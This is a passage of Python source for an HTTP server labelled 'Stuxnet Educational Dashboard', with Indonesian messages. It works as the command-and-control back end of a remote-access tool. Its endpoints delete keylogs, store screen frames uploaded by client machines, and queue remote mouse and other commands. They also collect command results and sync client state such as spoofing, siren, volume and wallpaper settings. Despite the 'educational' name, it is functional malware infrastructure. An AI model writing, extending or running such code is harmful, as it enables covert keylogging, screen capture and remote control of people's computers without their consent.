                    sid = str(d.get("sid") or "")[:64]
                except Exception:
                    sid = (params.get("sid") or [""])[0]
            else:
                sid = (params.get("sid") or [""])[0]
            removed = _keylog_delete(sid)
            if removed < 0:
                return self._error(500, "Gagal menghapus log.")
            return self._json({"ok": True, "deleted": removed, "sid": sid or "all"})

        if path == "/api/ldu":
            if not _is_admin_request(self):
                return self._error(403, "Hanya admin yang boleh mengubah LDU.")
            length = int(self.headers.get("Content-Length") or 0)
            if length <= 0 or length > 16384:
                return self._error(400, "Bad payload")
            try:
                d = json.loads(self.rfile.read(length).decode("utf-8"))
            except Exception:
                return self._error(400, "Invalid JSON")
            action = str(d.get("action") or "").strip().lower()
            state = _ldu_load()
            if action == "deploy":
                new_version = str(d.get("version") or "").strip()[:80]
                if not new_version:
                    return self._error(400, "Versi baru wajib diisi.")
                previous = state.get("version") or LDU_VERSION
                if previous == new_version:
                    previous = state.get("previous")
                state = {
                    "version": new_version,
                    "previous": previous,
                    "target": None,
                    "updated_at": time.time(),
                    "rollback_at": 0,
                }
                if not _ldu_save(state):
                    return self._error(500, "Gagal menyimpan state LDU.")
                return self._json({"ok": True, "action": "deploy", "state": state,
                                   "rollback_command": "POST /api/ldu {\"action\":\"rollback\"}"})
            if action == "rollback":
                target = str(d.get("target") or "").strip().lower()
                if target == "before_keylogger" or target == ROLLBACK_GIT_REF:
                    restored = ROLLBACK_GIT_REF
                    target_out = "before_keylogger"
                else:
                    if not state.get("previous"):
                        return self._error(400, "Tidak ada versi sebelumnya untuk di-rollback.")
                    restored = state["previous"]
                    target_out = None
                state = {
                    "version": restored,
                    "previous": None,
                    "target": target_out,
                    "updated_at": state.get("updated_at", 0),
                    "rollback_at": time.time(),
                }
                if not _ldu_save(state):
                    return self._error(500, "Gagal menyimpan state LDU.")
                resp = {"ok": True, "action": "rollback", "state": state,
                        "message": "Rollback ke %s dicatat." % restored}
                manifest = _ldu_rollback_manifest(target_out) if target_out else None
                if manifest:
                    resp["manifest"] = manifest
                return self._json(resp)
            return self._error(400, "Aksi LDU tidak dikenal. Gunakan: deploy | rollback.")

        if path in ("/api/frame", "/api/remote/command", "/api/remote/result"):
            length = int(self.headers.get("Content-Length") or 0)
            # Gambar 3 MB jadi ~4 MB setelah base64 + JSON, jadi beri ruang.
            limit = 2_000_000 if path == "/api/frame" else 12_000_000
            if length <= 0 or length > limit:
                return self._error(400, "Bad payload")
            raw = self.rfile.read(length)
            try:
                d = json.loads(raw.decode("utf-8"))
            except Exception:
                return self._error(400, "Invalid JSON")

            if path == "/api/frame":
                jpeg = str(d.get("jpeg") or "")
                if not jpeg:
                    return self._error(400, "Frame kosong.")
                jpeg = jpeg[:1_500_000]
                try:
                    raw_bytes = base64.b64decode(jpeg)
                except Exception:
                    raw_bytes = b""
                sid_raw = d.get("sid") or (params.get("sid") or [""])[0]
                ip, ip_source = _client_ip_info(self)
                label = d.get("hostname") or d.get("label") or ""
                with SESSIONS_LOCK:
                    sess = _resolve_client_locked(sid_raw, ip, label=label, touch=True, ip_source=ip_source)
                    f = sess["frame"]
                    f["jpeg"] = jpeg
                    f["raw"] = raw_bytes
                    f["ts"] = float(d.get("ts") or time.time())
                    f["w"] = int(d.get("w") or 0)
                    f["h"] = int(d.get("h") or 0)
                    now_f = time.time()
                    sess["last_sync"] = now_f
                    sess["last_seen"] = now_f
                    FRAME_NOTIFY.notify_all()
                    sid_out = sess["sid"]
                return self._json({"ok": True, "sid": sid_out})

            if path == "/api/remote/command":
                cmd = str(d.get("cmd") or "").strip().lower()
                if not cmd:
                    return self._error(400, "Perintah kosong.")
                cparams = d.get("params") if isinstance(d.get("params"), dict) else {}
                act = str(cparams.get("act") or "").lower()
                sid_raw = d.get("sid") or (params.get("sid") or [""])[0]
                with SESSIONS_LOCK:
                    _evict_sessions_locked()
                    sess = _resolve_web_locked(sid_raw, create=True)
                    cmds = sess["remote_commands"]
                    CMD_SEQ["n"] += 1
                    cid = CMD_SEQ["n"]
                    entry = {
                        "id": cid,
                        "cmd": cmd,
                        "params": cparams,
                        "ts": time.time(),
                    }
                    # Coalesce gerakan mouse yang masih antre supaya tidak menumpuk
                    # (kursor selalu pakai posisi/delta terbaru, bukan backlog lama).
                    if cmd == "mouse" and act == "move":
                        cmds[:] = [
                            c for c in cmds
                            if not (c.get("cmd") == "mouse" and
                                    str((c.get("params") or {}).get("act") or "").lower() in ("move", "delta"))
                        ]
                        cmds.append(entry)
                    elif cmd == "mouse" and act == "delta":
                        merged = False
                        for c in reversed(cmds):
                            if c.get("cmd") == "mouse":
                                if str((c.get("params") or {}).get("act") or "").lower() == "delta":
                                    try:
                                        cp = c["params"]
                                        cp["dx"] = int(float(cp.get("dx") or 0)) + int(float(cparams.get("dx") or 0))
                                        cp["dy"] = int(float(cp.get("dy") or 0)) + int(float(cparams.get("dy") or 0))
                                        merged = True
                                    except (TypeError, ValueError):
                                        pass
                                break
                        if not merged:
                            cmds.append(entry)
                    else:
                        cmds.append(entry)
                    if len(cmds) > 200:
                        cmds.pop(0)
                    sid_out = sess["sid"]
                return self._json({"ok": True, "id": cid, "sid": sid_out})

            raw_id = d.get("id")
            try:
                cid = int(raw_id)
            except (TypeError, ValueError):
                return self._error(400, "Invalid command id")
            sid_raw = d.get("sid") or (params.get("sid") or [""])[0]
            ip, ip_source = _client_ip_info(self)
            with SESSIONS_LOCK:
                sess = _resolve_client_locked(sid_raw, ip, touch=False, ip_source=ip_source)
                results = sess["remote_results"]
                results[cid] = {
                    "ok": bool(d.get("ok")),
                    "data": d.get("data"),
                    "error": d.get("error"),
                    "ts": time.time(),
                }
                while len(results) > MAX_RESULTS:
                    results.pop(next(iter(results)))
                sid_out = sess["sid"]
            return self._json({"ok": True, "sid": sid_out})

        if path == "/api/sync":
            length = int(self.headers.get("Content-Length") or 0)
            if length <= 0 or length > 65536:
                return self._error(400, "Bad payload")
            raw = self.rfile.read(length)
            try:
                d = json.loads(raw.decode("utf-8"))
            except Exception:
                return self._error(400, "Invalid JSON")
            sid_raw = d.get("sid") or (params.get("sid") or [""])[0]
            ip, ip_source = _client_ip_info(self)
            label = d.get("hostname") or d.get("label") or ""
            with SESSIONS_LOCK:
                _evict_sessions_locked()
                sess = _resolve_client_locked(sid_raw, ip, label=label, touch=True, ip_source=ip_source)
                if d.get("closed"):
                    # Closed Connection: hapus sesi seketika dari Multi Session + Camera Log.
                    SESSIONS.pop(sess["sid"], None)
                    _camera_purge(sess["sid"])
                    return self._json({"ok": True, "closed": True, "sid": sess["sid"]})
                st = sess["state"]
                if "frequency_hz" in d:
                    try:
                        st["frequency_hz"] = int(d["frequency_hz"])
                    except (TypeError, ValueError):
                        pass
                if "spoofing_active" in d: st["spoofing_active"] = bool(d["spoofing_active"])
                if "last_action" in d: st["last_action"] = str(d["last_action"])[:200]
                if "action_source" in d: st["action_source"] = str(d["action_source"])[:60]
                if "siren_running" in d: st["siren_running"] = bool(d.get("siren_running"))
                if "alert_sound_running" in d: st["alert_sound_running"] = bool(d.get("alert_sound_running"))
                if "current_volume" in d: st["current_volume"] = str(d.get("current_volume"))[:40]
                if "current_brightness" in d:
                    try:
                        st["current_brightness"] = int(d.get("current_brightness") or 0)
                    except (TypeError, ValueError):
                        pass
                if "current_wallpaper" in d: st["current_wallpaper"] = str(d.get("current_wallpaper"))[:120]
                now_s = time.time()
                st["updated_at"] = now_s
                sess["last_sync"] = now_s
                sess["last_seen"] = now_s
                pending = list(sess["pending_actions"])
                sess["pending_actions"].clear()
                commands = list(sess["remote_commands"])
                sess["remote_commands"].clear()
                sid_out = sess["sid"]
                label_out = sess["label"]
                total = len(_visible_sessions_locked(now_s))
            return self._json({"ok": True, "sid": sid_out, "label": label_out,
                               "pending_actions": pending, "commands": commands,
                               "session_count": total})
        self._error(404, "Endpoint POST tidak ditemukan.")


class ReusableThreadingHTTPServer(ThreadingHTTPServer):
    allow_reuse_address = True
    daemon_threads = True


def main():
    server = ReusableThreadingHTTPServer((HOST, PORT), Handler)
    print(f"Stuxnet Educational Dashboard berjalan di http://{HOST}:{PORT}", flush=True)
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        pass
    finally:
        server.server_close()


if __name__ == "__main__":
    main()
